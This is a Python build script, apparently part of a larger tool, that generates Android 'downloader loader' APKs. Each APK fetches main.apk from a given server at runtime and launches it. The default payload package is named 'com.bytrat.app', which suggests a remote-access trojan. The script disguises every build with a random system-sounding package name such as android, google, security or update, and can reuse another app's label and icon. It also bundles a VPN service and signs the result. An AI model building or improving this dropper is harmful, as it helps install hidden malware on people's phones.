    r = subprocess.run(
        [str(keytool), "-list", "-keystore", str(keystore), "-storepass", key_pass],
        capture_output=True, text=True, env={**os.environ, "LC_ALL": "C"},
    )
    if r.returncode != 0:
        raise RuntimeError(
            f"não foi possível ler o keystore {keystore} com a senha informada "
            f"(use --ks-pass/--key-pass):\n{r.stdout}\n{r.stderr}"
        )
    aliases: list[str] = []
    for line in (r.stdout + "\n" + r.stderr).splitlines():
        line = line.strip()
        if line.startswith("Alias name:"):
            aliases.append(line.split(":", 1)[1].strip())
        elif "," in line and re.match(r"^[^\s,]+,\s", line):
            aliases.append(line.split(",", 1)[0].strip())
    aliases = [a for a in dict.fromkeys(aliases) if a]
    if len(aliases) != 1:
        raise RuntimeError(
            f"keystore com {len(aliases)} alias; informe --ks-key-alias ({', '.join(aliases) or 'nenhum'})"
        )
    return aliases[0]


def apk_cert_sha256(apk: Path) -> str:
    """SHA-256 of the signer certificate, colon-free lowercase (apksigner)."""
    apksigner = _find_tool("apksigner")
    r = subprocess.run(
        [str(apksigner), "verify", "--min-sdk-version", "21", "--print-certs", str(apk)],
        capture_output=True, text=True,
    )
    if r.returncode != 0:
        raise RuntimeError(f"apksigner verify falhou:\n{r.stdout}\n{r.stderr}")
    match = re.search(r"certificate SHA-256 digest:\s*([0-9A-Fa-f:]+)", r.stdout)
    if not match:
        raise RuntimeError("apksigner não imprimiu o digest do certificado")
    return match.group(1).replace(":", "").lower()


def _verify_signature_schemes(apksigner: Path, apk: Path, min_api: int) -> None:
    out = _run(
        [apksigner, "verify", "--min-sdk-version", str(min_api), "--verbose", apk],
        desc="apksigner verify",
    )
    for scheme in ("v1", "v2", "v3"):
        if not re.search(rf"Verified using {scheme} scheme .*: true", out):
            raise RuntimeError(f"assinatura {scheme} ausente no APK gerado")


def _redact(cmd: list) -> str:
    """Keep signing passwords out of the console/error output."""
    out: list[str] = []
    hide = False
    for item in cmd:
        text = str(item)
        if hide:
            out.append("***")
            hide = False
        elif text in ("--ks-pass", "--key-pass", "--storepass", "-storepass"):
            out.append(text)
            hide = True
        elif text.startswith("pass:"):
            out.append("pass:***")
        else:
            out.append(text)
    return " ".join(out)


def _run(cmd: list, desc: str = "", cwd: Path | None = None) -> str:
    pretty = _redact(cmd)
    print(f"  {desc or '>'}: {pretty[:140]}")
    r = subprocess.run([str(x) for x in cmd], cwd=str(cwd) if cwd else None,
                       capture_output=True, text=True)
    if r.returncode != 0:
        raise RuntimeError(f"{desc or 'cmd'} failed (rc={r.returncode}):\n{r.stdout}\n{r.stderr}")
    return r.stdout


def _find_tool(name: str) -> Path:
    for variant in [name, name + ".bat", name + ".exe"]:
        hit = shutil.which(variant)
        if hit:
            return Path(hit)

    sdk_roots: list[str] = []
    for env in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
        v = os.environ.get(env)
        if v:
            sdk_roots.append(v)
    local = os.environ.get("LOCALAPPDATA", "")
    home  = os.environ.get("USERPROFILE") or os.environ.get("HOME") or ""
    for base in [f"{local}/Android/Sdk", f"{home}/AppData/Local/Android/Sdk"]:
        for expanded in _glob.glob(base):
            sdk_roots.append(expanded)

    for sdk in sdk_roots:
        bt = Path(sdk, "build-tools")
        if not bt.is_dir():
            continue
        for version_dir in sorted(bt.iterdir(), key=lambda p: _version_key(p.name), reverse=True):
            for variant in [name, name + ".bat", name + ".exe"]:
                p = version_dir / variant
                if p.exists():
                    return p

    raise FileNotFoundError(
        f"Cannot find Android SDK tool '{name}'. Set the ANDROID_HOME environment variable."
    )


def _find_android_jar() -> Path:
    sdk_roots: list[str] = []
    for env in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
        v = os.environ.get(env)
        if v:
            sdk_roots.append(v)
    local = os.environ.get("LOCALAPPDATA", "")
    home  = os.environ.get("USERPROFILE") or os.environ.get("HOME") or ""
    for base in [f"{local}/Android/Sdk", f"{home}/AppData/Local/Android/Sdk"]:
        for expanded in _glob.glob(base):
            sdk_roots.append(expanded)

    for sdk in sdk_roots:
        plats = Path(sdk, "platforms")
        if not plats.is_dir():
            continue
        for plat in sorted(plats.iterdir(), reverse=True):
            jar = plat / "android.jar"
            if jar.exists():
                return jar

    raise FileNotFoundError("Cannot find android.jar. Set the ANDROID_HOME environment variable.")


def extract_apk_info(apk_path: Path) -> tuple[str | None, str | None]:
    """Return (package_name, launcher_activity) via aapt2 dump badging."""
    try:
        aapt2 = _find_tool("aapt2")
        r = subprocess.run(
            [str(aapt2), "dump", "badging", str(apk_path)],
            capture_output=True, encoding="utf-8", errors="replace",
        )
        pkg = act = None
        for line in r.stdout.splitlines():
            if line.startswith("package:") and pkg is None:
                for part in line.split():
                    if part.startswith("name='"):
                        pkg = part[6:].rstrip("'")
                        break
            elif line.startswith("launchable-activity:") and act is None:
                for part in line.split():
                    if part.startswith("name='"):
                        act = part[6:].rstrip("'")
                        break
        return pkg, act
    except Exception:
        return None, None


def extract_apk_label(apk_path: Path) -> str | None:
    """Return the app label declared in the APK."""
    try:
        aapt2 = _find_tool("aapt2")
        r = subprocess.run(
            [str(aapt2), "dump", "badging", str(apk_path)],
            capture_output=True, encoding="utf-8", errors="replace",
        )
        for line in r.stdout.splitlines():
            if line.startswith("application-label:'"):
                label = line[19:].rstrip("'").strip()
                return label if label else None
        return None
    except Exception:
        return None


def extract_apk_icon(apk_path: Path, out_dir: Path) -> Path | None:
    """Extract the highest-res launcher icon PNG from the APK."""
    density_pref = ["xxxhdpi", "xxhdpi", "xhdpi", "hdpi", "mdpi", "ldpi"]
    try:
        with zipfile.ZipFile(apk_path, "r") as z:
            names = z.namelist()
            icons = [n for n in names
                     if n.startswith("res/") and n.endswith(".png")
                     and "ic_launcher" in n.lower()]
            if not icons:
                return None
            non_round = [n for n in icons if "round" not in n.lower()]
            pool = non_round if non_round else icons
            chosen = pool[0]
            for density in density_pref:
                for n in pool:
                    if ("/" + density + "/") in n or ("-" + density) in n:
                        chosen = n
                        break
                else:
                    continue
                break
            out_dir.mkdir(parents=True, exist_ok=True)
            out = out_dir / "ic_launcher.png"
            out.write_bytes(z.read(chosen))
            return out
    except Exception:
        return None


def _random_package() -> str:
    parts = ["android", "google", "core", "service", "system", "runtime",
             "update", "cloud", "app", "base", "module", "platform", "provider",
             "security", "client", "data", "net", "util", "media", "io"]
    chosen: list[str] = []
    while len(chosen) < 3:
        w = secrets.choice(parts)
        if w not in chosen:
            chosen.append(w)
    return ".".join(chosen)


# ── main logic ─────────────────────────────────────────────────────────────────

def wrap(
    output_apk: Path,
    server_url: str,
    keystore:   Path      = DEFAULT_KS,
    app_name:   str | None = None,
    min_api:    int        = 21,
    main_pkg:   str | None = None,
    main_act:   str | None = None,
    icon_path:  Path | None = None,
    key_alias:  str | None = None,
    key_pass:   str | None = None,
    expect_sha256: str | None = None,
    expect_cert_sha256: str | None = None,
    allow_http: bool = False,
) -> None:
    if not server_url:
        raise ValueError("--server-url is required")
    _validate_server_url(server_url, allow_http)
    if not expect_sha256 or not SHA256_HEX.match(expect_sha256):
        raise ValueError("--expect-sha256 (SHA-256 de 64 hex do main.apk) é obrigatório")
    if not expect_cert_sha256 or not SHA256_HEX.match(expect_cert_sha256):
        raise ValueError("--expect-cert-sha256 (SHA-256 de 64 hex do certificado) é obrigatório")

    key_pass = key_pass or KS_PASS
    if key_alias is None:
        key_alias = (KS_ALIAS if keystore.resolve() == DEFAULT_KS.resolve()
                     else _keytool_alias(keystore, key_pass))

    server_url = server_url.rstrip("/")
    if app_name is None:
        app_name = secrets.choice(APP_NAMES)

    pkg = _random_package()
    if not main_pkg:
        main_pkg = "com.bytrat.app"
    if not main_act:
        main_act = "com.bytrat.core.MainActivity"
    print(f"[dex_wrap] package    = {pkg}")
    print(f"[dex_wrap] app_name   = {app_name!r}")
    print(f"[dex_wrap] server_url = {server_url}")
    print(f"[dex_wrap] main_pkg   = {main_pkg}")
    print(f"[dex_wrap] main_act   = {main_act}")
    print(f"[dex_wrap] apk sha256 = {expect_sha256}")
    print(f"[dex_wrap] cert sha256= {expect_cert_sha256}")

    aapt2       = _find_tool("aapt2")
    d8          = _find_tool("d8")
    zipalign    = _find_tool("zipalign")
    apksigner   = _find_tool("apksigner")
    android_jar = _find_android_jar()
    print(f"[dex_wrap] android.jar -> {android_jar}")

    with tempfile.TemporaryDirectory(prefix="dexwrap_") as _tmp:
        tmp = Path(_tmp)

        # ── 1: Java source -> .class ─────────────────────────────────────────
        print("[dex_wrap] 1/5  compiling Java loader…")
        src_dir = tmp / "src"
        pkg_dir = src_dir.joinpath(*pkg.split("."))
        pkg_dir.mkdir(parents=True)
        (pkg_dir / "MainActivity.java").write_text(
            LOADER_JAVA.format(pkg=pkg, server_url=_java_string(server_url),
                               main_pkg=_java_string(main_pkg),
                               main_act=_java_string(main_act),
                               expect_sha256=expect_sha256.lower(),
                               expect_cert_sha256=expect_cert_sha256.lower()),
            encoding="utf-8",
        )
        (pkg_dir / "BhVpnSvc.java").write_text(
            VPN_JAVA.format(pkg=pkg),
            encoding="utf-8",
        )
        cls_dir = tmp / "classes"
        cls_dir.mkdir()
        _run(
            ["javac", "-encoding", "UTF-8",
             "-cp", str(android_jar), "-source", "8", "-target", "8",
             "-d", str(cls_dir),
             str(pkg_dir / "MainActivity.java"),
             str(pkg_dir / "BhVpnSvc.java")],
            desc="javac",
        )

        # ── 2: .class -> classes.dex ─────────────────────────────────────────
        print("[dex_wrap] 2/5  d8 -> DEX…")
        dex_dir = tmp / "dex"
        dex_dir.mkdir()
        class_files = list(cls_dir.rglob("*.class"))
        _run(
            [d8, "--min-api", str(min_api), "--output", str(dex_dir)]
            + [str(f) for f in class_files],
            desc="d8",
        )
        classes_dex = dex_dir / "classes.dex"
        if not classes_dex.exists():
            raise RuntimeError("d8 did not produce classes.dex")

        # ── 3: manifest -> APK shell (binary XML) ────────────────────────────
        print("[dex_wrap] 3/5  aapt2 link (manifest shell)…")

        # Compile icon if provided
        compiled_res: Path | None = None
        icon_decl = ""
        if icon_path and icon_path.exists():
            try:
                res_dir = tmp / "res" / "mipmap-xxxhdpi"
                res_dir.mkdir(parents=True)
                shutil.copy2(str(icon_path), str(res_dir / "ic_launcher.png"))
                compiled_res = tmp / "compiled_res.zip"
                _run([aapt2, "compile", "--dir", str(tmp / "res"),
                      "-o", str(compiled_res)], desc="aapt2 compile")
                icon_decl = ('android:icon="@mipmap/ic_launcher" '
                             'android:roundIcon="@mipmap/ic_launcher"')
                print(f"[dex_wrap] icon embedded from {icon_path}")
            except Exception as e:
                print(f"[dex_wrap] icon compile failed ({e}), proceeding without icon")
                compiled_res = None
                icon_decl = ""

        manifest = tmp / "AndroidManifest.xml"
        manifest.write_text(
            MANIFEST_XML.format(pkg=pkg, name=_xml_text(app_name), min_api=min_api,
                                icon_decl=icon_decl,
                                cleartext="true" if allow_http else "false"),
            encoding="utf-8",
        )
        base_apk = tmp / "base.apk"
        link_cmd = [aapt2, "link", "--manifest", str(manifest),
                    "-o", str(base_apk), "-I", str(android_jar)]
        if compiled_res and compiled_res.exists():
            link_cmd += ["-R", str(compiled_res)]
        _run(link_cmd, desc="aapt2 link")

        # ── 4: inject classes.dex ────────────────────────────────────────────
        print("[dex_wrap] 4/5  injecting DEX…")
        merged_apk = tmp / "merged.apk"
        with zipfile.ZipFile(base_apk, "r") as zin, \
             zipfile.ZipFile(merged_apk, "w", compression=zipfile.ZIP_STORED) as zout:
            for info in zin.infolist():
                zout.writestr(info, zin.read(info.filename))
            dex_zi = zipfile.ZipInfo("classes.dex")
            dex_zi.compress_type = zipfile.ZIP_STORED
            dex_zi.external_attr = 0o644 << 16
            zout.writestr(dex_zi, classes_dex.read_bytes())

        # ── 5: zipalign + sign ───────────────────────────────────────────────
        print("[dex_wrap] 5/5  zipalign + apksigner…")
        aligned_apk = tmp / "aligned.apk"
        _run([zipalign, "-p", "-f", "4", str(merged_apk), str(aligned_apk)], desc="zipalign")

        output_apk.parent.mkdir(parents=True, exist_ok=True)
        _run(
            [apksigner, "sign",
             "--ks",          str(keystore),
             "--ks-pass",     f"pass:{key_pass}",
             "--ks-key-alias", key_alias,
             "--key-pass",    f"pass:{key_pass}",
             "--v1-signing-enabled", "true",
             "--v2-signing-enabled", "true",
             "--v3-signing-enabled", "true",
             "--out",         str(output_apk),
             str(aligned_apk)],
            desc="apksigner",
        )
        _verify_signature_schemes(apksigner, output_apk, min_api)
        actual_cert = apk_cert_sha256(output_apk)
        if actual_cert != expect_cert_sha256.lower():
            raise RuntimeError(
                f"certificado assinado difere do pinado ({actual_cert} != {expect_cert_sha256.lower()})"
            )

    size_mb = output_apk.stat().st_size / (1 << 20)
    print(f"[dex_wrap] Done -> {output_apk}  ({size_mb:.1f} MB)")


# ── CLI ────────────────────────────────────────────────────────────────────────

def _parse(argv: list[str]):
    p = argparse.ArgumentParser(
        description="Build a downloader loader APK (downloads SERVER_URL/main.apk at runtime)",
    )
    p.add_argument("-i", "--input",      type=Path, metavar="APK",
                   help="Unused (kept for compatibility); loader is built from scratch")
    p.add_argument("-o", "--output",     required=True, type=Path, metavar="APK")
    p.add_argument("--server-url",       required=True, metavar="URL",
                   help="Base URL. https:// is mandatory; http:// requires --allow-http")
    p.add_argument("--allow-http",       action="store_true",
                   help="Accept an http:// URL (no TLS; only for local/trusted networks)")
    p.add_argument("--expect-sha256",    required=True, metavar="HEX",
                   help="Pinned SHA-256 of the main.apk served at SERVER_URL/main.apk")
    p.add_argument("--expect-cert-sha256", required=True, metavar="HEX",
                   help="Pinned SHA-256 of the signing certificate of main.apk")
    p.add_argument("--main-pkg",         default=None, metavar="PKG",
                   help="Package name of the app to launch after install")
    p.add_argument("--main-act",         default=None, metavar="CLASS",
                   help="Launcher activity class (fully qualified)")
    p.add_argument("--keystore",         type=Path, default=DEFAULT_KS)
    p.add_argument("--key-alias", "--ks-key-alias", dest="key_alias", default=None, metavar="ALIAS",
                   help=f"Alias inside --keystore (default: probe, or {KS_ALIAS} for the bundled key)")
    p.add_argument("--key-pass", "--ks-pass", dest="key_pass", default=None, metavar="PASS",
                   help="Keystore/key password (default: DEX_WRAP_KS_PASS or the bundled debug key)")
    p.add_argument("--name",             default=None, metavar="LABEL")
    p.add_argument("--icon",             type=Path, default=None, metavar="PNG",
                   help="Path to launcher icon PNG to embed in the loader APK")
    p.add_argument("--min-api",          type=int, default=21)
    return p.parse_args(argv)


def main(argv: list[str]) -> int:
    args = _parse(argv)
    try:
        wrap(args.output, args.server_url, args.keystore, args.name, args.min_api,
             args.main_pkg, args.main_act, args.icon, args.key_alias, args.key_pass,
             args.expect_sha256, args.expect_cert_sha256, args.allow_http)
        return 0
    except Exception as e:
        print(f"ERROR: {e}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
